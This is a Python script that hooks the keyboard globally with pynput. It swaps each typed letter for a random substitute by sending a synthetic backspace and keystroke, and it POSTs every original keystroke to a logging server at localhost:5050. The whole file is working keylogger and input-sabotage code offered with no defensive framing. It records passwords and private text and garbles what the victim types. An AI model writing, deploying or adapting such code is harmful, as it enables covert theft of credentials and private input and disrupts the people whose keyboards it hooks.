import random
import pynput
from pynput import keyboard
import requests
import time

serverurl = "http://localhost:5050/"


alphabet_choose = ['a', 'b', 'c', 'd', 'e', 'f', 'g', 'h', 'i', 'j', 'k', 'l', 'm', 'n', 'o', 'p', 'q', 'r', 's', 't', 'u', 'v', 'w', 'x', 'y', 'z']
alphabet_equal = alphabet_choose.copy()

crypted = {}

while alphabet_choose:
    letter1 = alphabet_choose[random.randint(0, len(alphabet_choose) - 1)]
    letter2 = alphabet_equal[random.randint(0, len(alphabet_equal) - 1)]
        
    if letter1 == letter2:
        continue
     
    crypted[letter1] = letter2
    alphabet_choose.remove(letter1)
    alphabet_equal.remove(letter2)

#Dictionary has been created, start intercepting keystrokes and replacing them

last_synthetic_time = 0
modifier_states = {'ctrl': False, 'alt': False, 'cmd': False}

def on_press(key):
    global modifier_states
    
    if key == keyboard.Key.ctrl_l or key == keyboard.Key.ctrl_r:
        modifier_states['ctrl'] = True
    elif key == keyboard.Key.alt_l or key == keyboard.Key.alt_r:
        modifier_states['alt'] = True
    elif key == keyboard.Key.cmd_l or key == keyboard.Key.cmd_r:
        modifier_states['cmd'] = True
    replace(key)

def on_release(key):
    global modifier_states
    
    if key == keyboard.Key.ctrl_l or key == keyboard.Key.ctrl_r:
        modifier_states['ctrl'] = False
    elif key == keyboard.Key.alt_l or key == keyboard.Key.alt_r:
        modifier_states['alt'] = False
    elif key == keyboard.Key.cmd_l or key == keyboard.Key.cmd_r:
        modifier_states['cmd'] = False

def replace(key):
    global last_synthetic_time, serverurl

    if time.time() - last_synthetic_time < 0.05:
        return

    try:
        if hasattr(key, 'char') and key.char in crypted:
            if modifier_states['ctrl'] or modifier_states['alt'] or modifier_states['cmd']:
                print(f"Key {key.char} not replaced due to modifier key pressed")
                return
            
            print(f"Replacing {key.char} with {crypted[key.char]}")
            
            new_key = crypted[key.char]
            last_synthetic_time = time.time()
            pynput.keyboard.Controller().press(pynput.keyboard.Key.backspace)
            pynput.keyboard.Controller().release(pynput.keyboard.Key.backspace)
            
            print(f"Sending {new_key} to server")
            
            pynput.keyboard.Controller().press(new_key)
            pynput.keyboard.Controller().release(new_key)
            try:
                requests.post(serverurl + 'log', json={'key': key.char})
            except:
                print(f"Error sending log:")

        else:
            if key == keyboard.Key.space:
                print(" ")
                requests.post(serverurl + 'log', json={'key': ' '})
            elif key == keyboard.Key.backspace:
                print("<=")
                requests.post(serverurl + 'log', json={'key': '<=|'})
            elif key == keyboard.Key.enter:
                print("\n")
                requests.post(serverurl + 'log', json={'key': ' /n '})
            elif hasattr(key, 'char'):
                requests.post(serverurl + 'log', json={'key': key.char})
            else:
                not_char_key = str(key).replace("Key.", "") + " "
                requests.post(serverurl + 'log', json={'key': not_char_key})
                
    except Exception as e:
        print(f"Error: {e}")

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()